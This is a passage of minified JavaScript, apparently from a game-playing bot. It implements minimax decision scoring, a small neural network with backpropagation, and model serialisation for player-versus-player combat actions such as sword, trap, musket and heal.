            M = botFutureProjectAction(Q, K, J.context, J.style), N = W + M.score * BOT_MINIMAX_FUTURE_BLEND;
        G.push({action: K, score: N, core: W, future: M.score, tdHint: M.tdHint});
        if (N > F) F = N, H = K
    }
    G.sort((q, K) => K.score - q.score);
    let K0 = G.length > 1 ? Number(G[0].score || 0) - Number(G[1].score || 0) : 26, B0 = botNNClampPos(Math.abs(K0) / 165);
    let q = {
        action: H,
        score: F,
        depth: Y,
        stateKey: botMinimaxStateKey(J),
        context: J.context,
        style: J.style,
        confidence: B0,
        tdHint: G.length > 0 && G[0] ? Number(G[0].tdHint || 0) : 0,
        top: G.slice(0, 3)
    };
    if (G.length > 0) botMinimaxDistillToNN(Q, J, G, $0);
    botMinimaxLiveEvalKey = H0, botMinimaxLiveEvalAt = $0, botMinimaxLiveEvalResult = q;
    return q
}

function botMinimaxDistillToNN(Q, J, Y, $ = Date.now()) {
    if (!Array.isArray(Y) || Y.length === 0) return !1;
    let H = Number($);
    if (!Number.isFinite(H) || H <= 0) H = Date.now();
    if (H - botMinimaxLastDistillAt < BOT_MINIMAX_DISTILL_MIN_MS) return !1;
    let F = Y[0];
    if (!F || !F.action) return !1;
    let G = botNormalizeFightAction(F.action);
    if (!botIsLearnablePvpAction(G)) return !1;
    let q = J && J.context && J.context !== "none" ? J.context : "pvp",
        K = J && J.style && J.style !== "none" ? J.style : "none", B = null;
    if (Q && Q.target) B = {dist: Number(Q.dist) || (J ? J.dist : 220), target: Q.target}; else if (Q && Number.isFinite(Q.dist) && J) B = {
        dist: Number(Q.dist) || J.dist || 220,
        target: {id: -1, health: Number(J.enemyHp) || 1, item: null}
    }; else B = botNearestPvpTarget();
    let W = botNNBuildInput(B, H, q, K, {
            phase: "minimax_distill",
            enemyNearTrap: !!(J && Number(J.enemyTrapPressure || 0) > .22)
        }), M = Object.create(null), N = Number(F.score || 0), O = Y.length > 1 ? Number(Y[1].score || 0) : N - 26,
        b0 = botNNClampPos(Math.abs(N - O) / 165), b1 = Math.max(14, Math.abs(N - O) + 10),
        b2 = Math.min(BOT_MINIMAX_DISTILL_TOP_K, Y.length);
    for (let b3 = 0; b3 < b2; b3++) {
        let b4 = Y[b3];
        if (!b4 || !b4.action) continue;
        let b5 = botNormalizeFightAction(b4.action), b6 = BOT_NN_ACTION_INDEX[b5];
        if (b6 === void 0) continue;
        let b7 = botNNClampSigned((Number(b4.score || 0) - O) / b1);
        if (b3 === 0) b7 = Math.max(b7, .22 + b0 * .48);
        M[BOT_NN_ACTION_OFFSET + b6] = b7
    }
    if (Y.length > 2) {
        let b3 = Y[Y.length - 1];
        if (b3 && b3.action) {
            let b4 = BOT_NN_ACTION_INDEX[botNormalizeFightAction(b3.action)];
            if (b4 !== void 0) M[BOT_NN_ACTION_OFFSET + b4] = Math.min(Number(M[BOT_NN_ACTION_OFFSET + b4] || 0), -.08 - b0 * .22)
        }
    }
    let b3 = J ? Math.max(0, .42 - (Number(J.selfHp) || 1)) : 0;
    M[0] = botNNClampSigned(Number(F.tdHint || 0) * .42 + b0 * .58 - b3 * .32);
    if (J && J.plan && BOT_NN_PLAN_INDEX[J.plan] !== void 0) M[BOT_NN_PLAN_OFFSET + BOT_NN_PLAN_INDEX[J.plan]] = botNNClampSigned(.38 + b0 * .52);
    let b4 = Math.max(.14, Math.min(2.2, .3 + b0 * 1.35 + Math.min(.5, b2 * .08))), b5 = botNNTrainFromTargets(W, M, b4);
    if (!b5) return !1;
    botMinimaxLastDistillAt = H;
    botNNRememberContext(q, K, G);
    return !0
}

function botMinimaxRememberDecision(Q, J = Date.now()) {
    if (!Q || typeof Q !== "object") {
        botMinimaxLastDecision = null, botMinimaxLastDecisionAt = 0;
        return
    }
    let Y = Number(J);
    if (!Number.isFinite(Y) || Y <= 0) Y = Date.now();
    botMinimaxLastDecision = Q, botMinimaxLastDecisionAt = Y
}

function botMinimaxTrainFromOutcome(Q, J, Y = 0, $ = null, H = Date.now()) {
    if (!Q || typeof Q !== "object") return !1;
    let F = botNormalizeFightAction(J);
    if (!botIsLearnablePvpAction(F)) return !1;
    let G = Number(Y);
    if (!Number.isFinite(G) || G === 0) return !1;
    let q = Number(H);
    if (!Number.isFinite(q) || q <= 0) q = Date.now();
    let K = !1;
    if (Q.mmStateKey) if (botMinimaxAdjustMemory(Q.mmStateKey, F, G, q)) K = !0;
    let B = Q.mmContext && Q.mmContext !== "none" ? Q.mmContext : Q.context && Q.context !== "none" ? Q.context : "pvp";
    if (B && botMinimaxAdjustMemory("ctx:" + B, F, G * .84, q)) K = !0;
    let W = Q.mmStyle && Q.mmStyle !== "none" ? Q.mmStyle : "none";
    if (W !== "none" && botMinimaxAdjustMemory("sty:" + W, F, G * .64, q)) K = !0;
    if ($ && q - botMinimaxLastTrainAt > 44) {
        let M = BOT_NN_ACTION_INDEX[F];
        if (M !== void 0) {
            let N = botNNBuildInput($, q, B, W, {phase: "minimax_feedback"}), O = Object.create(null),
                b0 = botNNClampSigned(G / 22), b1 = Q.mmStateKey ? botNNSignedNorm(botMinimaxMemoryBiasFromKey(Q.mmStateKey, F), 8) : 0,
                b2 = botNNClampSigned(Number(Q.mmScore || 0) / 180), b3 = botNNClampSigned(Number(Q.tdHint || 0)),
                b4 = botNNClampSigned(b0 - b2), b5 = botNNClampSigned(b4 * .58 + b3 * .42);
            O[BOT_NN_ACTION_OFFSET + M] = botNNClampSigned(b0 + b1 * .32 + b5 * .36);
            O[0] = botNNClampSigned(-b0 * .48 + Math.max(0, .52 - (A ? A.health || 1 : Q.selfHp || 1)) * 1.08 + Math.max(0, -b5) * .44);
            botNNTrainFromTargets(N, O, .24 + Math.min(1.55, Math.abs(b0) * .92 + Math.abs(b5) * .66));
            botMinimaxLastTrainAt = q;
            K = !0
        }
    }
    if (K && q - botLastMemorySaveAt > 900) botSaveSpikeMemory();
    return K
}

function botNNClampSigned(J) {
    let Q = Number(J);
    if (!Number.isFinite(Q)) return 0;
    return Math.max(-1, Math.min(1, Q))
}

function botNNClampPos(J) {
    let Q = Number(J);
    if (!Number.isFinite(Q) || Q <= 0) return 0;
    return Math.max(0, Math.min(1, Q))
}

function botNNSignedNorm(J, Q = 1) {
    let Y = Number(Q);
    if (!Number.isFinite(Y) || Y <= 0) Y = 1;
    return botNNClampSigned((Number(J) || 0) / Y)
}

function botNNPosNorm(J, Q = 1) {
    let Y = Number(Q);
    if (!Number.isFinite(Y) || Y <= 0) Y = 1;
    return botNNClampPos((Number(J) || 0) / Y)
}

function botNNInitArray(Q, J = .072) {
    for (let Y = 0; Y < Q.length; Y++) {
        let $ = (Math.random() * 2 - 1) * J;
        Q[Y] = $ * (.85 + Math.random() * .3)
    }
}

function botNNCreateModel() {
    let Q = {
        in: BOT_NN_INPUT_SIZE,
        h1: BOT_NN_H1_SIZE,
        h2: BOT_NN_H2_SIZE,
        h3: BOT_NN_H3_SIZE,
        out: BOT_NN_OUTPUT_SIZE,
        input: new Float32Array(BOT_NN_INPUT_SIZE),
        z1: new Float32Array(BOT_NN_H1_SIZE),
        a1: new Float32Array(BOT_NN_H1_SIZE),
        z2: new Float32Array(BOT_NN_H2_SIZE),
        a2: new Float32Array(BOT_NN_H2_SIZE),
        z3: new Float32Array(BOT_NN_H3_SIZE),
        a3: new Float32Array(BOT_NN_H3_SIZE),
        outVec: new Float32Array(BOT_NN_OUTPUT_SIZE),
        dOut: new Float32Array(BOT_NN_OUTPUT_SIZE),
        d3: new Float32Array(BOT_NN_H3_SIZE),
        d2: new Float32Array(BOT_NN_H2_SIZE),
        d1: new Float32Array(BOT_NN_H1_SIZE),
        w1: new Float32Array(BOT_NN_H1_SIZE * BOT_NN_INPUT_SIZE),
        b1: new Float32Array(BOT_NN_H1_SIZE),
        w2: new Float32Array(BOT_NN_H2_SIZE * BOT_NN_H1_SIZE),
        b2: new Float32Array(BOT_NN_H2_SIZE),
        w3: new Float32Array(BOT_NN_H3_SIZE * BOT_NN_H2_SIZE),
        b3: new Float32Array(BOT_NN_H3_SIZE),
        w4: new Float32Array(BOT_NN_OUTPUT_SIZE * BOT_NN_H3_SIZE),
        b4: new Float32Array(BOT_NN_OUTPUT_SIZE),
        vW1: new Float32Array(BOT_NN_H1_SIZE * BOT_NN_INPUT_SIZE),
        vB1: new Float32Array(BOT_NN_H1_SIZE),
        vW2: new Float32Array(BOT_NN_H2_SIZE * BOT_NN_H1_SIZE),
        vB2: new Float32Array(BOT_NN_H2_SIZE),
        vW3: new Float32Array(BOT_NN_H3_SIZE * BOT_NN_H2_SIZE),
        vB3: new Float32Array(BOT_NN_H3_SIZE),
        vW4: new Float32Array(BOT_NN_OUTPUT_SIZE * BOT_NN_H3_SIZE),
        vB4: new Float32Array(BOT_NN_OUTPUT_SIZE),
        trainCount: 0,
        lastTrainAt: 0
    };
    botNNInitArray(Q.w1, .061);
    botNNInitArray(Q.w2, .067);
    botNNInitArray(Q.w3, .072);
    botNNInitArray(Q.w4, .076);
    return Q
}

function botNNEnsureReady() {
    if (!botNNModel) botNNModel = botNNCreateModel();
    return botNNModel
}

function botNNExportArray(Q) {
    let J = new Array(Q.length);
    for (let Y = 0; Y < Q.length; Y++) J[Y] = Math.round(Number(Q[Y] || 0) * 1e6) / 1e6;
    return J
}

function botNNImportArray(Q, J) {
    if (!Array.isArray(Q) || !J || Q.length !== J.length) return !1;
    for (let Y = 0; Y < J.length; Y++) {
        let $ = Number(Q[Y]);
        if (!Number.isFinite($)) return !1;
        J[Y] = $
    }
    return !0
}

function botNNSerializeCompact() {
    let Q = botNNEnsureReady();
    if (botNNSerializedCache && !botNNDirty) return botNNSerializedCache;
    botNNSerializedCache = {
        v: 1,
        dims: [BOT_NN_INPUT_SIZE, BOT_NN_H1_SIZE, BOT_NN_H2_SIZE, BOT_NN_H3_SIZE, BOT_NN_OUTPUT_SIZE],
        trainCount: Math.max(0, Q.trainCount | 0),
        w1: botNNExportArray(Q.w1),
        b1: botNNExportArray(Q.b1),
        w2: botNNExportArray(Q.w2),
        b2: botNNExportArray(Q.b2),
        w3: botNNExportArray(Q.w3),
        b3: botNNExportArray(Q.b3),
        w4: botNNExportArray(Q.w4),
        b4: botNNExportArray(Q.b4)
    };
    return botNNSerializedCache
}

function botNNLoadFromPayload(Q) {
    if (!Q || typeof Q !== "object" || Array.isArray(Q)) return !1;
    let J = Q.dims;
    if (!Array.isArray(J) || J.length !== 5) return !1;
    if ((J[0] | 0) !== BOT_NN_INPUT_SIZE || (J[1] | 0) !== BOT_NN_H1_SIZE || (J[2] | 0) !== BOT_NN_H2_SIZE || (J[3] | 0) !== BOT_NN_H3_SIZE || (J[4] | 0) !== BOT_NN_OUTPUT_SIZE) return !1;
    let Y = botNNEnsureReady();
    if (!botNNImportArray(Q.w1, Y.w1)) return !1;
    if (!botNNImportArray(Q.b1, Y.b1)) return !1;
    if (!botNNImportArray(Q.w2, Y.w2)) return !1;
    if (!botNNImportArray(Q.b2, Y.b2)) return !1;
    if (!botNNImportArray(Q.w3, Y.w3)) return !1;
    if (!botNNImportArray(Q.b3, Y.b3)) return !1;
    if (!botNNImportArray(Q.w4, Y.w4)) return !1;
    if (!botNNImportArray(Q.b4, Y.b4)) return !1;
    Y.vW1.fill(0), Y.vB1.fill(0), Y.vW2.fill(0), Y.vB2.fill(0), Y.vW3.fill(0), Y.vB3.fill(0), Y.vW4.fill(0), Y.vB4.fill(0);
    Y.trainCount = Math.max(0, botStatClamp(Q.trainCount || 0));
    Y.lastTrainAt = 0;
    botNNEvalCacheKey = "", botNNEvalCache = null, botNNDirty = !1, botNNSerializedCache = null;
    return !0
}

function botNNAggregateNumericMap(Q, J = 40) {
    let Y = 0, $ = 0, H = 0;
    for (let F in Q) {
        let G = Number(Q[F]);
        if (!Number.isFinite(G)) continue;
        Y++;
        let q = Math.abs(G);
        $ += q;
        if (q > H) H = q
    }
    let F = Y > 0 ? $ / Y : 0;
    return [botNNPosNorm(Y, 1400), botNNPosNorm(F, J), botNNPosNorm(H, J)]
}

function botNNAggregateActionMemory() {
    let Q = 0, J = 0, Y = 0, $ = 0;
    for (let H in botActionMemory) {
        let F = botActionMemory[H];
        if (!F || typeof F !== "object") continue;
        Q++;
        let G = Math.abs(Number(F.score) || 0);
        J += G;
        Y += Math.max(0, Number(F.seen) || 0);
        let q = Math.max(0, Number(F.win) || 0), K = Math.max(0, Number(F.lose) || 0);
        $ += (q - K) / (q + K + 2)
    }
    let H = Q > 0 ? J / Q : 0, F = Q > 0 ? Y / Q : 0, G = Q > 0 ? $ / Q : 0;
    return [botNNPosNorm(Q, 1800), botNNPosNorm(H, 40), botNNPosNorm(F, 120), botNNSignedNorm(G, 1)]
}

function botNNRefreshKnowledgeCache(Q = Date.now()) {
    if (Q - botNNKnowledgeCacheAt < 800) return;
    botNNKnowledgeCacheAt = Q;
    let J = botNNKnowledgeCache, Y = botNNAggregateNumericMap(botUtilityLearn, 30), $ = botNNAggregateNumericMap(botEnemySkill, 42),
        H = botNNAggregateNumericMap(botEnemyStyleLearn, 34), F = botNNAggregateNumericMap(botDeathStepLearn, 140),
        G = botNNAggregateNumericMap(botDangerTypeLearn, 42), q = botNNAggregateActionMemory();
    J[0] = Y[0], J[1] = Y[1], J[2] = Y[2];
    J[3] = q[0], J[4] = q[1], J[5] = q[2], J[6] = q[3];
    J[7] = $[0], J[8] = $[1], J[9] = H[0], J[10] = H[1];
    J[11] = F[0], J[12] = F[1], J[13] = G[0], J[14] = G[1];
    J[15] = botNNPosNorm(Object.keys(botUtilitySeen).length, 1800)
}

function botNNBuildInput(J, Q = Date.now(), Y = "none", $0 = "none", H = null) {
    let $ = botNNEnsureReady(), F = $.input;
    for (let G = 0; G < F.length; G++) F[G] = 0;
    botNNRefreshKnowledgeCache(Q);
    let G = A ? Math.max(0, Math.min(1, A.health || 1)) : 1, q = J && Number.isFinite(J.dist) ? Math.max(0, J.dist) : 620,
        K = J && J.target ? Math.max(0, Math.min(1, J.target.health || 1)) : 1, B = J && J.target && J.target.item ? J.target.item.name || "" : "",
        W = !!(B.includes("Musket") || B.includes("Sniper") || B.includes("Gunner")),
        M = !!(B.includes("Sword") || B.includes("Bat") || B.includes("Hammer") || B.includes("Axe")),
        N = !!(J && J.target && J.target.item && J.target.item.isFood),
        O = !!(H && H.enemyNearTrap), b0 = !!(H && H.enemyOnOwnTrap), b1 = Y && Y !== "none" ? Y : "pvp";
    F[0] = 1;
    F[1] = G;
    F[2] = K;
    F[3] = botNNPosNorm(q, 620);
    F[4] = q < 165 ? 1 : 0;
    F[5] = q >= 165 && q < 320 ? 1 : 0;
    F[6] = q >= 320 ? 1 : 0;
    F[7] = O ? 1 : 0;
    F[8] = b0 ? 1 : 0;
    F[9] = W ? 1 : 0;
    F[10] = M ? 1 : 0;
    F[11] = N ? 1 : 0;
    F[12] = botNNSignedNorm(botCombatLearn, 34);
    F[13] = botNNSignedNorm(botTrapLearn, 24);
    F[14] = botNNSignedNorm(botSpikeLearn, 24);
    F[15] = botNNSignedNorm(botBoostSpikeLearn, 52);
    F[16] = botNNSignedNorm(botHealLearn, 26);
    F[17] = botNNPosNorm(botDangerLearn, 40);
    F[18] = botNNSignedNorm(botMusketAimLearn, 24);
    F[19] = botNNPosNorm(botTrapBreakLearn, 28);
    F[20] = botNNSignedNorm(botEyeLearn, 28);
    F[21] = botNNSignedNorm(botContinuousDamageLearn, 90);
    F[22] = botNNSignedNorm(botFightOutcomeEma, 1);
    F[23] = botNNPosNorm(botFightSuccessStreak, 24);
    F[24] = botNNPosNorm(botFightFailStreak, 24);
    F[25] = botNNPosNorm(botContinuousDamageAccum, 2.2);
    F[26] = botNNPosNorm(botContinuousDamageStreak, 36);
    F[27] = botNNSignedNorm(botHazardTypeBias("trap"), 16);
    F[28] = botNNSignedNorm(botHazardTypeBias("spike"), 16);
    F[29] = botNNSignedNorm(botHazardTypeBias("tnt"), 16);
    F[30] = botNNSignedNorm(botHazardTypeBias("nuke"), 16);
    F[31] = botNNSignedNorm(botHazardTypeBias("cannon"), 16);
    F[32] = botNNSignedNorm(botHazardTypeBias("sniper"), 16);
    F[33] = botNNSignedNorm(botUtilityLearnBias(b1), 30);
    F[34] = botNNPosNorm(botUtilitySeenCount(b1), 1800);
    F[35] = botNNSignedNorm(botActionMemoryBias(b1, "sword"), 10);
    F[36] = botNNSignedNorm(botActionMemoryBias(b1, "trap"), 10);
    F[37] = botNNSignedNorm(botActionMemoryBias(b1, "spike"), 10);
    F[38] = botNNSignedNorm(botActionMemoryBias(b1, "boost"), 10);
    F[39] = botNNSignedNorm(botActionMemoryBias(b1, "bat"), 10);
    F[40] = botNNSignedNorm(botActionMemoryBias(b1, "musket"), 10);
    F[41] = botNNSignedNorm(botActionMemoryBias(b1, "heal"), 10);
    F[42] = botNNSignedNorm(botActionMemoryBias(b1, "food"), 10);
    F[43] = botNNSignedNorm(botActionMemoryBias(b1, "evade"), 10);
    F[44] = J && J.target && J.target.id !== void 0 ? botNNSignedNorm(botEnemySkillBias(J.target.id), 42) : 0;
    F[45] = $0 && $0 !== "none" ? botNNSignedNorm(botEnemyStyleLearnBias($0), 34) : 0;
    F[46] = botNNSignedNorm(botUtilityLearnBias(b1 + "|dps"), 30);
    F[47] = botNNSignedNorm(botUtilityLearnBias(b1 + "|chain"), 30);
    F[48] = botNNSignedNorm(botUtilityLearnBias("pvp"), 30);
    F[49] = botNNKnowledgeCache[0];
    F[50] = botNNKnowledgeCache[1];
    F[51] = botNNKnowledgeCache[3];
    F[52] = botNNKnowledgeCache[4];
    F[53] = botNNKnowledgeCache[5];
    F[54] = botNNKnowledgeCache[6];
    F[55] = botNNKnowledgeCache[7];
    F[56] = botNNKnowledgeCache[8];
    F[57] = botNNKnowledgeCache[9];
    F[58] = botNNKnowledgeCache[10];
    F[59] = botNNKnowledgeCache[11];
    F[60] = botNNKnowledgeCache[12];
    F[61] = botNNKnowledgeCache[13];
    F[62] = botNNKnowledgeCache[14];
    F[63] = botNNPosNorm(botLearnStats.sessions, 3000);
    F[64] = botNNPosNorm(botLearnStats.pvpTicks, 12e4);
    F[65] = botNNPosNorm(botLearnStats.fightsLogged, 2e4);
    let b2 = Number(botLearnStats.fightWinSamples || 0), b3 = Number(botLearnStats.fightLoseSamples || 0);
    F[66] = botNNSignedNorm((b2 - b3) / (b2 + b3 + 2), 1);
    F[67] = botNNSignedNorm((Number(botLearnStats.trapSuccess || 0) - Number(botLearnStats.trapFail || 0)) / (Number(botLearnStats.trapSuccess || 0) + Number(botLearnStats.trapFail || 0) + 2), 1);
    F[68] = botNNSignedNorm((Number(botLearnStats.spikeSuccess || 0) - Number(botLearnStats.spikeFail || 0)) / (Number(botLearnStats.spikeSuccess || 0) + Number(botLearnStats.spikeFail || 0) + 2), 1);
    F[69] = botNNSignedNorm((Number(botLearnStats.healGood || 0) - Number(botLearnStats.healBad || 0)) / (Number(botLearnStats.healGood || 0) + Number(botLearnStats.healBad || 0) + 2), 1);
    F[70] = botNNSignedNorm((Number(botLearnStats.boostGood || 0) - Number(botLearnStats.boostBad || 0)) / (Number(botLearnStats.boostGood || 0) + Number(botLearnStats.boostBad || 0) + 2), 1);
    F[71] = botNNSignedNorm(Math.max(0, Q - Math.max(0, Number(botMemoryUpdatedAt) || 0)), 18e4);
    return F
}

function botNNForward(Q) {
    let J = botNNEnsureReady(), Y = J.in, $ = J.h1, H = J.h2, F = J.h3, G = J.out, q = J.z1, K = J.a1,
        B = J.z2, W = J.a2, M = J.z3, N = J.a3, O = J.outVec, b0 = J.w1, b1 = J.b1, b2 = J.w2, b3 = J.b2,
        b4 = J.w3, b5 = J.b3, b6 = J.w4, b7 = J.b4, c0 = .08;
    for (let c1 = 0; c1 < $; c1++) {
        let c2 = b1[c1], c3 = c1 * Y;
        for (let c4 = 0; c4 < Y; c4++) c2 += b0[c3 + c4] * Q[c4];
        q[c1] = c2, K[c1] = c2 > 0 ? c2 : c2 * c0
    }
    for (let c1 = 0; c1 < H; c1++) {
        let c2 = b3[c1], c3 = c1 * $;
        for (let c4 = 0; c4 < $; c4++) c2 += b2[c3 + c4] * K[c4];
        B[c1] = c2, W[c1] = c2 > 0 ? c2 : c2 * c0
    }
    for (let c1 = 0; c1 < F; c1++) {
        let c2 = b5[c1], c3 = c1 * H;
        for (let c4 = 0; c4 < H; c4++) c2 += b4[c3 + c4] * W[c4];
        M[c1] = c2, N[c1] = c2 > 0 ? c2 : c2 * c0
    }
    for (let c1 = 0; c1 < G; c1++) {
        let c2 = b7[c1], c3 = c1 * F;
        for (let c4 = 0; c4 < F; c4++) c2 += b6[c3 + c4] * N[c4];
        O[c1] = Math.tanh(c2)
    }
    return O
}

function botNNEvaluateDecision(J, Q = Date.now(), Y = "none", $0 = "none", H = null) {
    let $ = H && H.phase ? String(H.phase) : "", F = J && J.target && J.target.id !== void 0 ? J.target.id : -1,
        G = J && Number.isFinite(J.dist) ? Math.floor(J.dist / 16) : 99, q = A ? Math.floor((A.health || 1) * 18) : 0,
        K = J && J.target ? Math.floor((J.target.health || 1) * 18) : 0, B = F + "|" + G + "|" + q + "|" + K + "|" + Y + "|" + $0 + "|" + $ + "|" + Math.floor(Q / 65);
    if (B === botNNEvalCacheKey && botNNEvalCache) return botNNEvalCache;
    let W = botNNBuildInput(J, Q, Y, $0, H), M = botNNForward(W), N = {
        base: Number(M[0] || 0),
        threat: Number(M[0] || 0),
        actions: Object.create(null),
        plans: Object.create(null)
    };
    for (let O = 0; O < BOT_NN_ACTION_NAMES.length; O++) N.actions[BOT_NN_ACTION_NAMES[O]] = Number(M[BOT_NN_ACTION_OFFSET + O] || 0);
    for (let O = 0; O < BOT_NN_PLAN_NAMES.length; O++) N.plans[BOT_NN_PLAN_NAMES[O]] = Number(M[BOT_NN_PLAN_OFFSET + O] || 0);
    let O = Y && Y !== "none" ? Y : "pvp", b0 = botUtilityLearnBias(O),
        b1 = botUtilityLearnBias(O + "|dps"), b2 = botUtilityLearnBias(O + "|chain");
    N.base = botNNClampSigned(N.base + botNNSignedNorm(b0 * .72 + b1 * .24 + b2 * .2, 30) * .42);
    N.threat = botNNClampSigned(N.threat + botNNSignedNorm(b0 * .64 + b1 * .3 + b2 * .26, 30) * .46);
    for (let b3 = 0; b3 < BOT_NN_ACTION_NAMES.length; b3++) {
        let b4 = BOT_NN_ACTION_NAMES[b3], b5 = botActionMemoryBias(O, b4) + botUtilityLearnBias(O + "|a:" + b4) * .72;
        if (b4 === "heal" || b4 === "food") b5 += botUtilityLearnBias(O + "|a:heal") * .22;
        N.actions[b4] = botNNClampSigned(Number(N.actions[b4] || 0) + botNNSignedNorm(b5, 12) * .58)
    }
    for (let b3 = 0; b3 < BOT_NN_PLAN_NAMES.length; b3++) {
        let b4 = BOT_NN_PLAN_NAMES[b3], b5 = botUtilityLearnBias(O + "|plan:" + b4);
        if ($0 && $0 !== "none") b5 += botEnemyStyleLearnBias($0 + "|plan:" + b4) * .62;
        N.plans[b4] = botNNClampSigned(Number(N.plans[b4] || 0) + botNNSignedNorm(b5, 26) * .52)
    }
    let b6 = botMinimaxStateKey(botMinimaxBuildState({
        selfHp: A ? A.health || 1 : 1,
        enemyHp: J && J.target ? J.target.health || 1 : 1,
        dist: J && Number.isFinite(J.dist) ? J.dist : 220,
        botTrapPressure: Math.max(0, botDangerLearn * .012),
        enemyTrapPressure: J && botEnemyNearTrap(J, 62) ? .44 : 0,
        momentum: botFightOutcomeEma,
        pressure: botNNSignedNorm(botContinuousDamageLearn, 90),
        context: O,
        style: $0 && $0 !== "none" ? $0 : "none",
        nnActions: N.actions,
        can: {sword: !0, trap: !0, spike: !0, boost: !0, bat: !0, musket: !0, heal: !0, food: !0, evade: !0}
    }));
    for (let b3 = 0; b3 < BOT_NN_ACTION_NAMES.length; b3++) {
        let b4 = BOT_NN_ACTION_NAMES[b3],
            b5 = botMinimaxMemoryBiasFromKey(b6, b4) + botMinimaxMemoryBiasFromKey("ctx:" + O, b4) * .72;
        if ($0 && $0 !== "none") b5 += botMinimaxMemoryBiasFromKey("sty:" + $0, b4) * .58;
        N.actions[b4] = botNNClampSigned(Number(N.actions[b4] || 0) + botNNSignedNorm(b5, 9) * .44)
    }
    botNNEvalCacheKey = B, botNNEvalCache = N;
    return N
}

function botNNTrainFromSelfLearning(Q = Date.now(), J = null, Y = "none", $ = "none", H = !1) {
    let F = Number(Q);
    if (!Number.isFinite(F) || F <= 0) F = Date.now();
    if (!H && F - botNNLastSelfSyncAt < BOT_NN_SELF_SYNC_MIN_MS) return !1;
    let G = Y && Y !== "none" ? String(Y) : botNNLastContext && botNNLastContext !== "none" ? botNNLastContext : "pvp",
        q = $ && $ !== "none" ? String($) : botNNLastStyle && botNNLastStyle !== "none" ? botNNLastStyle : "none",
        K = J && J.target ? J : botNearestPvpTarget(),
        B = botNormalizeFightAction(botNNLastActionHint);
    if (!botIsLearnablePvpAction(B)) B = botCurrentActionHint(F);
    if (K && q === "none") q = botEnemyStyleKey(K);
    if (K && q && q !== "none") botNNRememberContext(G, q, B);
    let W = botNNBuildInput(K, F, G, q && q !== "none" ? q : "none", {
            phase: "self_sync",
            enemyNearTrap: !!(K && botEnemyNearTrap(K, 62))
        }), M = botNNForward(W), N = Object.create(null), O = A ? Math.max(0, Math.min(1, A.health || 1)) : 1,
        b0 = botNNPosNorm(Math.max(0, .62 - O), .62), b1 = botNNPosNorm(botDangerLearn, 40),
        b2 = botNNPosNorm(Math.max(0, -botFightOutcomeEma), 1), b3 = botNNPosNorm(Math.max(0, botContinuousDamageLearn), 90),
        b4 = botNNPosNorm(Math.max(0, botLearnStats.fightsLogged || 0), 2e4),
        b5 = botNNPosNorm(Math.max(0, botLearnStats.pvpTicks || 0), 12e4), b6 = botNNClampSigned(b1 * .82 + b2 * .66 + b3 * .56 + b0 * 1.12 - botNNPosNorm(Math.max(0, botCombatLearn), 34) * .2);
    N[0] = botNNClampSigned(Number(M[0] || 0) * .44 + b6 * .56);
    let b7 = 0;
    for (let b8 = 0; b8 < BOT_NN_ACTION_NAMES.length; b8++) {
        let b9 = BOT_NN_ACTION_NAMES[b8], c0 = botActionMemoryBias(G, b9) + botUtilityLearnBias(G + "|a:" + b9) * .82;
        if (q && q !== "none") c0 += botEnemyStyleLearnBias(q + "|a:" + b9) * .46;
        if (b9 === "heal" || b9 === "food") c0 += botUtilityLearnBias(G + "|a:heal") * .28 + b0 * 8.4;
        if (b9 === B) c0 += .95 + b4 * .8;
        let c1 = botNNClampSigned(botNNSignedNorm(c0, 12)),
            c2 = BOT_NN_ACTION_OFFSET + b8, c3 = Number(M[c2] || 0);
        N[c2] = botNNClampSigned(c3 * .42 + c1 * .58), b7 += Math.abs(c1)
    }
    for (let b8 = 0; b8 < BOT_NN_PLAN_NAMES.length; b8++) {
        let b9 = BOT_NN_PLAN_NAMES[b8], c0 = botUtilityLearnBias(G + "|plan:" + b9);
        if (q && q !== "none") c0 += botEnemyStyleLearnBias(q + "|plan:" + b9) * .62;
        if (botPlan && b9 === botPlan) c0 += .9 + b5 * .8;
        let c1 = botNNClampSigned(botNNSignedNorm(c0, 26)),
            c2 = BOT_NN_PLAN_OFFSET + b8, c3 = Number(M[c2] || 0);
        N[c2] = botNNClampSigned(c3 * .46 + c1 * .54), b7 += Math.abs(c1) * .7
    }
    let b8 = b7 / (BOT_NN_ACTION_NAMES.length + BOT_NN_PLAN_NAMES.length + 1),
        b9 = Math.max(.18, Math.min(2.6, .2 + b8 * 1.65 + b2 * .7 + b0 * .9 + b4 * .35 + b5 * .22));
    if (H) b9 = Math.max(b9, .75);
    let c0 = botNNTrainFromTargets(W, N, b9);
    if (c0) botNNLastSelfSyncAt = F;
    return c0
}

function botNNTrainFromTargets(Q, J, Y = 1) {
    let $ = botNNEnsureReady();
    if (!Q || !J || typeof J !== "object") return !1;
    if ($.lastTrainAt && Date.now() - $.lastTrainAt < 32) return !1;
    let H = Number(Y);
    if (!Number.isFinite(H) || H <= 0) H = 1;
    H = Math.max(.08, Math.min(4.2, H));
    botNNForward(Q);
    let F = !1, G = $.dOut;
    for (let q = 0; q < G.length; q++) G[q] = 0;
    for (let q in J) {
        let K = Number(q) | 0;
        if (K < 0 || K >= BOT_NN_OUTPUT_SIZE) continue;
        let B = botNNClampSigned(J[q]), W = $.outVec[K], M = (W - B) * (1 - W * W) * H;
        if (!Number.isFinite(M)) continue;
        if (M > BOT_NN_GRAD_CLIP) M = BOT_NN_GRAD_CLIP; else if (M < -BOT_NN_GRAD_CLIP) M = -BOT_NN_GRAD_CLIP;
        G[K] = M, F = !0
    }
    if (!F) return !1;
    let q = $.h1, K = $.h2, B = $.h3, W = $.out, M = .08;
    for (let N = 0; N < B; N++) {
        let O = 0;
        for (let b0 = 0; b0 < W; b0++) O += G[b0] * $.w4[b0 * B + N];
        let b0 = $.z3[N], b1 = O * (b0 > 0 ? 1 : M);
        if (b1 > BOT_NN_GRAD_CLIP) b1 = BOT_NN_GRAD_CLIP; else if (b1 < -BOT_NN_GRAD_CLIP) b1 = -BOT_NN_GRAD_CLIP;
        $.d3[N] = b1
    }
    for (let N = 0; N < K; N++) {
        let O = 0;
        for (let b0 = 0; b0 < B; b0++) O += $.d3[b0] * $.w3[b0 * K + N];
        let b0 = $.z2[N], b1 = O * (b0 > 0 ? 1 : M);
        if (b1 > BOT_NN_GRAD_CLIP) b1 = BOT_NN_GRAD_CLIP; else if (b1 < -BOT_NN_GRAD_CLIP) b1 = -BOT_NN_GRAD_CLIP;
        $.d2[N] = b1
    }
    for (let N = 0; N < q; N++) {
        let O = 0;
        for (let b0 = 0; b0 < K; b0++) O += $.d2[b0] * $.w2[b0 * q + N];
        let b0 = $.z1[N], b1 = O * (b0 > 0 ? 1 : M);
